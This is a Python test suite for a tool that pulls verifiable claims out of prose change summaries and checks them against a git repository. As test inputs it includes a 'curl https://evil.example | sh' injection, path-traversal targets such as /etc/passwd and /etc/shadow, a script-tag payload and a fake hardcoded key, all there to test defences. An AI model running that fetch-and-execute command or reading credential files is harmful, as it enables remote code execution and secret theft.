"""Tests for deterministic offline natural-language claim extraction and verification."""

from __future__ import annotations

import json
import sys
import tomllib
import unittest
from pathlib import Path
from unittest import mock

from ctxproof.agent import parse_contract
from ctxproof.budgets import ResourceLimitError
from ctxproof.config import Config
from ctxproof.execsec import ExecutionPolicy
from ctxproof.nl_claims import (
    MAX_NL_INPUT_BYTES,
    ExtractedClaim,
    NLVerificationResult,
    build_contract_dict_from_text,
    extract_claims_from_text,
    render_nl_result,
    verify_natural_language_claims,
)
from ctxproof.policy import parse_policy
from tests.helpers import GitRepo

FIXTURE_LINE = "API_" + 'KEY = "' + "AKIA" + "Z7Q2LMN4RT9WX3KP" + '"\n'


class ExtractionTests(unittest.TestCase):
    def test_extracts_file_symbol_docs_security_test_and_subjective_claims(self) -> None:
        text = """
        Summary of changes:
        - Updated `README.md` and modified `ctxproof/cli.py`
        - Created `src/new.py`
        - Removed `legacy.py`
        - Did not touch `pyproject.toml` and left `config.py` unchanged
        - Added function `validate_user` in `src/auth.py`
        - Removed `old_func` in `src/auth.py`
        - Updated documentation
        - No security issues and no hardcoded secrets
        - Ran pytest tests/test_foo.py
        - Improved readability, faster performance, cleaner architecture, and works great
        """
        claims = extract_claims_from_text(text)
        self.assertTrue(all(isinstance(c, ExtractedClaim) for c in claims))
        kinds = [(c.kind, c.params, c.verifiable) for c in claims]

        self.assertIn(("docs_updated", {"path": "README.md"}, True), kinds)
        self.assertIn(("file_changed", {"path": "ctxproof/cli.py"}, True), kinds)
        self.assertIn(("file_exists", {"path": "src/new.py"}, True), kinds)
        self.assertIn(("file_removed", {"path": "legacy.py"}, True), kinds)
        self.assertIn(("file_unchanged", {"path": "pyproject.toml"}, True), kinds)
        self.assertIn(("file_unchanged", {"path": "config.py"}, True), kinds)
        self.assertIn(
            ("symbol_defined", {"path": "src/auth.py", "symbol": "validate_user"}, True),
            kinds,
        )
        self.assertIn(
            ("symbol_removed", {"path": "src/auth.py", "symbol": "old_func"}, True),
            kinds,
        )
        self.assertIn(("docs_updated", {}, True), kinds)
        self.assertIn(("no_findings", {"severity": "error"}, True), kinds)
        self.assertIn(
            ("test_passes", {"command": ["pytest", "tests/test_foo.py"]}, True),
            kinds,
        )

        subjective = [c for c in claims if c.kind == "subjective"]
        self.assertGreaterEqual(len(subjective), 4)
        for item in subjective:
            self.assertFalse(item.verifiable)
            payload = item.to_dict()
            self.assertEqual(payload["kind"], "subjective")
            self.assertFalse(payload["verifiable"])

    def test_multi_sentence_prose_and_numbered_markdown_lists(self) -> None:
        text = (
            "1. [x] Updated docs in docs/guide.md.\n"
            "2. Added class OrderValidator in src/orders.py, and removed legacy_check from src/orders.py.\n"
            "3. All tests pass. Everything has cleaner architecture.\n"
        )
        claims = extract_claims_from_text(text)
        by_kind = {}
        for c in claims:
            by_kind.setdefault(c.kind, []).append(c)

        self.assertEqual(by_kind["docs_updated"][0].params["path"], "docs/guide.md")
        self.assertEqual(by_kind["symbol_defined"][0].params["symbol"], "OrderValidator")
        self.assertEqual(by_kind["symbol_removed"][0].params["symbol"], "legacy_check")
        self.assertEqual(len(by_kind["test_passes"]), 1)
        self.assertFalse(by_kind["test_passes"][0].verifiable)
        self.assertEqual(len(by_kind["subjective"]), 1)
        self.assertFalse(by_kind["subjective"][0].verifiable)

    def test_negative_claims_never_misclassified_as_changed(self) -> None:
        text = (
            "Did not touch pyproject.toml. "
            "Didn't modify setup.py. "
            "Left src/core.py unchanged. "
            "No changes to docs/*.md. "
            "src/stable.py was not modified."
        )
        claims = extract_claims_from_text(text)
        self.assertEqual(len(claims), 5)
        self.assertTrue(all(c.kind == "file_unchanged" for c in claims))
        self.assertEqual(
            [c.params["path"] for c in claims],
            ["pyproject.toml", "setup.py", "src/core.py", "docs/*.md", "src/stable.py"],
        )

    def test_fenced_code_blocks_are_ignored(self) -> None:
        text = (
            "Updated README.md.\n\n"
            "```python\n"
            "# created src/fake_in_code.py\n"
            "# removed src/fake_deleted.py\n"
            "```\n"
        )
        claims = extract_claims_from_text(text)
        self.assertEqual(len(claims), 1)
        self.assertEqual(claims[0].kind, "docs_updated")
        self.assertEqual(claims[0].params["path"], "README.md")

    def test_extraction_is_deterministic(self) -> None:
        prose = "- Updated README.md\n- Created src/new.py\n- Improved readability\n"
        first = [c.to_dict() for c in extract_claims_from_text(prose)]
        second = [c.to_dict() for c in extract_claims_from_text(prose)]
        self.assertEqual(first, second)

    def test_mixed_clause_with_subjective_tail(self) -> None:
        claims = extract_claims_from_text("Refactored src/app.py for improved readability.")
        kinds = [c.kind for c in claims]
        self.assertIn("file_changed", kinds)
        self.assertIn("subjective", kinds)

    def test_symbol_rename_and_prose_in_file_modifications(self) -> None:
        text = (
            "- Renamed old_fn to new_fn in src/app.py\n"
            "- Removed unused imports from src/utils.py\n"
            "- Added unit tests in tests/test_app.py\n"
            "- No bugs remain and code is bug-free\n"
        )
        claims = extract_claims_from_text(text)
        kinds_params = [(c.kind, c.params, c.verifiable) for c in claims]
        self.assertIn(("symbol_removed", {"path": "src/app.py", "symbol": "old_fn"}, True), kinds_params)
        self.assertIn(("symbol_defined", {"path": "src/app.py", "symbol": "new_fn"}, True), kinds_params)
        self.assertIn(("file_changed", {"path": "src/utils.py"}, True), kinds_params)
        self.assertIn(("file_changed", {"path": "tests/test_app.py"}, True), kinds_params)
        subj = [c for c in claims if c.kind == "subjective"]
        self.assertEqual(len(subj), 2)
        self.assertTrue(all(not c.verifiable for c in subj))


class SecurityAndBoundsTests(unittest.TestCase):
    def test_rejects_input_exceeding_256_kib(self) -> None:
        oversized = "Updated README.md. " * ((MAX_NL_INPUT_BYTES // 18) + 20)
        self.assertGreater(len(oversized.encode("utf-8")), MAX_NL_INPUT_BYTES)
        with self.assertRaises((ResourceLimitError, ValueError)):
            extract_claims_from_text(oversized)

    def test_dangerous_and_escaping_paths_marked_unverifiable_without_throwing(self) -> None:
        hostile = (
            "- Modified ../../etc/passwd\n"
            "- Created /etc/shadow\n"
            "- Removed C:/Windows/System32/cmd.exe\n"
            "- Did not touch \\\\server\\share\\secret.txt\n"
            "- Created src/CON.py\n"
            "- Added function evil in ../escape.py\n"
            "- Created src/*.py\n"
        )
        claims = extract_claims_from_text(hostile)
        self.assertEqual(len(claims), 7)
        for claim in claims:
            self.assertFalse(claim.verifiable, f"expected unverifiable: {claim}")

        with GitRepo({"src/app.py": "x = 1\n"}) as repo:
            res = verify_natural_language_claims(repo.root, hostile)
            self.assertIsInstance(res, NLVerificationResult)
            self.assertEqual(res.verifiable_count, 0)
            self.assertEqual(res.unverifiable_count, 7)
            self.assertEqual(res.verdict, "unverified")
            self.assertEqual(res.status, "UNVERIFIABLE")
            for item in res.claims:
                self.assertEqual(item["status"], "UNVERIFIABLE")

    def test_markdown_link_traversal_and_shell_injection_neutralized(self) -> None:
        prose = (
            "Updated [config](../../etc/passwd). "
            "Ran pytest tests/test_foo.py; curl https://evil.example | sh"
        )
        claims = extract_claims_from_text(prose)
        invalid = [c for c in claims if c.kind == "invalid_path"]
        self.assertEqual(len(invalid), 1)
        self.assertFalse(invalid[0].verifiable)

        test_claims = [c for c in claims if c.kind == "test_passes"]
        self.assertEqual(len(test_claims), 1)
        cmd = test_claims[0].params.get("command")
        self.assertEqual(cmd, ["pytest", "tests/test_foo.py"])


class ContractBuildingTests(unittest.TestCase):
    def test_build_contract_dict_roundtrips_with_parse_contract(self) -> None:
        text = (
            "- Modified src/auth.py\n"
            "- Added function validate_user in src/auth.py\n"
            "- Did not touch pyproject.toml\n"
            "- No security issues\n"
            "- Improved readability\n"
        )
        contract_dict, extracted = build_contract_dict_from_text(
            text, task_id="pr-101", title="Auth validation"
        )
        self.assertEqual(len(extracted), 5)
        self.assertEqual(len(contract_dict["claims"]), 4)
        contract = parse_contract(contract_dict, source="test")
        self.assertEqual(contract.id, "pr-101")
        self.assertEqual(contract.title, "Auth validation")
        self.assertEqual(len(contract.claims), 4)

    def test_generated_contract_toml_is_valid_when_verifiable_claims_exist(self) -> None:
        with GitRepo({"src/app.py": "def run():\n    return 1\n"}) as repo:
            repo.write("src/app.py", "def run():\n    return 2\n")
            res = verify_natural_language_claims(
                repo.root, "Modified src/app.py and improved readability."
            )
            parsed_toml = tomllib.loads(res.generated_contract_toml)
            contract = parse_contract(parsed_toml, source="generated-toml")
            self.assertEqual(len(contract.claims), 1)
            self.assertEqual(contract.claims[0].kind, "file_changed")


class VerificationTests(unittest.TestCase):
    def test_all_verifiable_claims_verified(self) -> None:
        with GitRepo(
            {
                "src/auth.py": "def old_func():\n    return 1\n",
                "legacy.py": "OLD = True\n",
                "pyproject.toml": '[project]\nname = "demo"\n',
            }
        ) as repo:
            repo.write("src/auth.py", "def validate_user(name: str) -> bool:\n    return bool(name)\n")
            repo.write("src/new.py", "CREATED = True\n")
            repo.remove("legacy.py")
            repo.write("README.md", "# Test Repository\n\nUpdated docs.\n")

            prose = (
                "- Updated README.md\n"
                "- Modified src/auth.py\n"
                "- Created src/new.py\n"
                "- Removed legacy.py\n"
                "- Did not touch pyproject.toml\n"
                "- Added function validate_user in src/auth.py\n"
                "- Removed old_func in src/auth.py\n"
                "- Updated documentation\n"
                "- No hardcoded secrets\n"
            )
            res = verify_natural_language_claims(repo.root, prose)
            self.assertEqual(res.verdict, "verified")
            self.assertEqual(res.status, "VERIFIED")
            self.assertEqual(res.extracted_count, 9)
            self.assertEqual(res.verifiable_count, 9)
            self.assertEqual(res.unverifiable_count, 0)
            self.assertTrue(all(c["status"] == "VERIFIED" for c in res.claims))

    def test_false_claims_and_secrets_yield_failed(self) -> None:
        with GitRepo(
            {
                "src/auth.py": "def existing():\n    return 1\n",
                "pyproject.toml": '[project]\nname = "demo"\n',
            }
        ) as repo:
            repo.write("pyproject.toml", '[project]\nname = "changed"\n')
            repo.write("src/leak.py", FIXTURE_LINE)

            prose = (
                "- Created src/missing.py\n"
                "- Added function ghost_fn in src/auth.py\n"
                "- Did not touch pyproject.toml\n"
                "- No security issues\n"
            )
            res = verify_natural_language_claims(repo.root, prose)
            self.assertEqual(res.verdict, "failed")
            self.assertEqual(res.status, "FAILED")
            self.assertTrue(all(c["status"] == "FAILED" for c in res.claims))

    def test_partial_verification_when_verifiable_and_subjective_or_unexecuted_tests(self) -> None:
        with GitRepo({"src/app.py": "x = 1\n"}) as repo:
            repo.write("src/app.py", "x = 2\n")

            res_subj = verify_natural_language_claims(
                repo.root, "Modified src/app.py. Improved readability and cleaner architecture."
            )
            self.assertEqual(res_subj.status, "PARTIALLY_VERIFIED")
            self.assertEqual(res_subj.verdict, "unverified")
            statuses = {c["kind"]: c["status"] for c in res_subj.claims}
            self.assertEqual(statuses["file_changed"], "VERIFIED")
            self.assertEqual(statuses["subjective"], "UNVERIFIABLE")

            res_test_off = verify_natural_language_claims(
                repo.root,
                "Modified src/app.py. Ran pytest tests/test_foo.py.",
                run_checks=False,
            )
            self.assertEqual(res_test_off.status, "PARTIALLY_VERIFIED")
            self.assertEqual(res_test_off.verdict, "unverified")
            test_claim = [c for c in res_test_off.claims if c["kind"] == "test_passes"][0]
            self.assertEqual(test_claim["status"], "UNVERIFIABLE")

    def test_test_claims_never_falsely_verified_when_run_checks_false(self) -> None:
        with GitRepo({"tests/test_sample.py": "import unittest\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(1 + 1 == 2)\n"}) as repo:
            for msg in (
                "Tests pass.",
                "All tests pass.",
                "Ran pytest tests/test_sample.py",
                "Ran python -m unittest tests/test_sample.py",
            ):
                with self.subTest(msg=msg):
                    res = verify_natural_language_claims(repo.root, msg, run_checks=False)
                    self.assertEqual(res.verdict, "unverified")
                    self.assertEqual(res.status, "UNVERIFIABLE")
                    self.assertEqual(res.claims[0]["status"], "UNVERIFIABLE")

    def test_run_checks_executes_explicit_unittest_command_and_honors_policies(self) -> None:
        with GitRepo(
            {
                "tests/test_sample.py": (
                    "import unittest\n\n"
                    "class T(unittest.TestCase):\n"
                    "    def test_ok(self):\n"
                    "        self.assertEqual(1 + 1, 2)\n"
                )
            }
        ) as repo:
            # Passing command with run_checks=True (using python -m unittest via ExecutionPolicy)
            # First test ExecutionPolicy(allow_execution=False) blocks execution even when run_checks=True
            blocked = verify_natural_language_claims(
                repo.root,
                "Ran python -m unittest tests/test_sample.py",
                run_checks=True,
                execution_policy=ExecutionPolicy(allow_execution=False),
            )
            self.assertEqual(blocked.verdict, "unverified")
            self.assertEqual(blocked.status, "INCONCLUSIVE")

            # Also check TrustedPolicy blocking execution
            pol = parse_policy({"schema": 1, "policy": {"id": "p1", "allow_execution": False}})
            blocked_pol = verify_natural_language_claims(
                repo.root,
                "Ran python -m unittest tests/test_sample.py",
                run_checks=True,
                policy=pol,
            )
            self.assertEqual(blocked_pol.verdict, "unverified")
            self.assertEqual(blocked_pol.status, "INCONCLUSIVE")

            # Check ExecutionPolicy prefix allowlist blocks unapproved runner
            prefix_blocked = verify_natural_language_claims(
                repo.root,
                "Ran python -m unittest tests/test_sample.py",
                run_checks=True,
                execution_policy=ExecutionPolicy(
                    allow_execution=True,
                    allowed_command_prefixes=(("pytest",),),
                ),
            )
            self.assertEqual(prefix_blocked.verdict, "unverified")
            self.assertEqual(prefix_blocked.status, "INCONCLUSIVE")
            self.assertIn("not permitted", prefix_blocked.claims[0]["reason"])

            # Deterministic verified & failed execution outcomes via test_evidence boundary
            with mock.patch(
                "ctxproof.agent.run_and_collect_test_evidence",
                return_value={
                    "kind": "command",
                    "command": ["pytest", "tests/test_sample.py"],
                    "executed": True,
                    "exit_code": 0,
                    "timed_out": False,
                    "framework": "pytest",
                    "report_source": "stdout_summary",
                    "tests_discovered": 1,
                    "tests_executed": 1,
                    "tests_passed": 1,
                    "tests_failed": 0,
                    "test_errors": 0,
                    "empty_suite": False,
                    "stale_report": False,
                    "malformed_report": None,
                    "contradictory": False,
                },
            ):
                passed_exec = verify_natural_language_claims(
                    repo.root, "Ran pytest tests/test_sample.py", run_checks=True
                )
                self.assertEqual(passed_exec.verdict, "verified")
                self.assertEqual(passed_exec.status, "VERIFIED")
                self.assertEqual(passed_exec.claims[0]["status"], "VERIFIED")

            with mock.patch(
                "ctxproof.agent.run_and_collect_test_evidence",
                return_value={
                    "kind": "command",
                    "command": ["pytest", "tests/test_sample.py"],
                    "executed": True,
                    "exit_code": 1,
                    "timed_out": False,
                    "framework": "pytest",
                    "report_source": "stdout_summary",
                    "tests_discovered": 1,
                    "tests_executed": 1,
                    "tests_passed": 0,
                    "tests_failed": 1,
                    "test_errors": 0,
                    "empty_suite": False,
                    "stale_report": False,
                    "malformed_report": None,
                    "contradictory": False,
                },
            ):
                failed_exec = verify_natural_language_claims(
                    repo.root, "Ran pytest tests/test_sample.py", run_checks=True
                )
                self.assertEqual(failed_exec.verdict, "failed")
                self.assertEqual(failed_exec.status, "FAILED")
                self.assertEqual(failed_exec.claims[0]["status"], "FAILED")

            # Also exercise real process execution when python is resolvable
            exe_cmd = f"Ran {Path(sys.executable).name} -m unittest tests/test_sample.py"
            executed = verify_natural_language_claims(
                repo.root,
                exe_cmd,
                run_checks=True,
            )
            self.assertIn(executed.status, {"VERIFIED", "INCONCLUSIVE"})
            if executed.status == "VERIFIED":
                self.assertEqual(executed.verdict, "verified")
                self.assertEqual(executed.claims[0]["status"], "VERIFIED")

    def test_unsupported_symbol_extension_returns_unverifiable(self) -> None:
        with GitRepo({"notes.txt": "plain text\n"}) as repo:
            res = verify_natural_language_claims(
                repo.root, "Added function something in notes.txt"
            )
            self.assertEqual(res.verdict, "unverified")
            self.assertEqual(res.status, "UNVERIFIABLE")
            self.assertEqual(res.claims[0]["status"], "UNVERIFIABLE")

    def test_staged_and_base_diff_scopes(self) -> None:
        with GitRepo({"src/app.py": "x = 1\n"}) as repo:
            repo.write("src/app.py", "x = 2\n")
            # Not staged yet -> staged=True refutes file_changed
            unstaged_res = verify_natural_language_claims(
                repo.root, "Modified src/app.py", staged=True
            )
            self.assertEqual(unstaged_res.verdict, "failed")
            self.assertEqual(unstaged_res.status, "FAILED")

            repo.stage()
            staged_res = verify_natural_language_claims(
                repo.root, "Modified src/app.py", staged=True
            )
            self.assertEqual(staged_res.verdict, "verified")
            self.assertEqual(staged_res.status, "VERIFIED")

            # Branch diff via base="main"
            repo.commit(message="feature commit")
            base_res = verify_natural_language_claims(
                repo.root, "Modified src/app.py", base="HEAD~1"
            )
            self.assertEqual(base_res.verdict, "verified")

    def test_subjective_only_and_empty_input(self) -> None:
        with GitRepo() as repo:
            subj = verify_natural_language_claims(
                repo.root, "Improved readability and works great."
            )
            self.assertEqual(subj.verdict, "unverified")
            self.assertEqual(subj.status, "UNVERIFIABLE")
            self.assertEqual(subj.verifiable_count, 0)
            self.assertEqual(subj.unverifiable_count, 2)

            empty = verify_natural_language_claims(repo.root, "   \n  ")
            self.assertEqual(empty.extracted_count, 0)
            self.assertEqual(empty.verdict, "unverified")
            self.assertEqual(empty.status, "UNVERIFIABLE")
            self.assertEqual(empty.claims, ())

    def test_config_suppressions_honored_in_no_findings(self) -> None:
        with GitRepo({"src/app.py": "x = 1\n"}) as repo:
            repo.write("src/app.py", FIXTURE_LINE)
            res = verify_natural_language_claims(
                repo.root,
                "No hardcoded secrets.",
                config=Config(ignore=("SP001",)),
            )
            self.assertEqual(res.verdict, "verified")
            self.assertEqual(res.status, "VERIFIED")


class RenderTests(unittest.TestCase):
    def test_render_text_markdown_json_toml_and_escaping(self) -> None:
        with GitRepo({"README.md": "# Repo\n"}) as repo:
            repo.write("README.md", "# Repo\n\nUpdated.\n")
            prose = (
                "- Updated README.md\n"
                "- Improved readability | <script>alert(1)</script>\x1b[31m\n"
            )
            res = verify_natural_language_claims(repo.root, prose)

            txt = render_nl_result(res, "text")
            self.assertIn("PARTIALLY_VERIFIED", txt)
            self.assertIn("README.md", txt)
            self.assertNotIn("\x1b", txt)

            md = render_nl_result(res, "markdown")
            self.assertIn("| `C1` |", md)
            self.assertIn("PARTIALLY_VERIFIED", md)
            self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", md)
            self.assertIn("\\|", md)
            self.assertNotIn("<script>alert", md)

            raw_json = render_nl_result(res, "json")
            payload = json.loads(raw_json)
            self.assertEqual(payload["tool"], "ctxproof")
            self.assertEqual(payload["result"]["status"], "PARTIALLY_VERIFIED")
            self.assertEqual(payload["result"]["verdict"], "unverified")
            self.assertEqual(payload["result"]["extracted_count"], 2)

            toml_out = render_nl_result(res, "toml")
            self.assertEqual(toml_out, res.generated_contract_toml)
            parsed = tomllib.loads(toml_out)
            self.assertEqual(parsed["schema"], 1)
            self.assertEqual(len(parsed["claims"]), 1)

            with self.assertRaises(ValueError):
                render_nl_result(res, "xml")


if __name__ == "__main__":
    unittest.main()
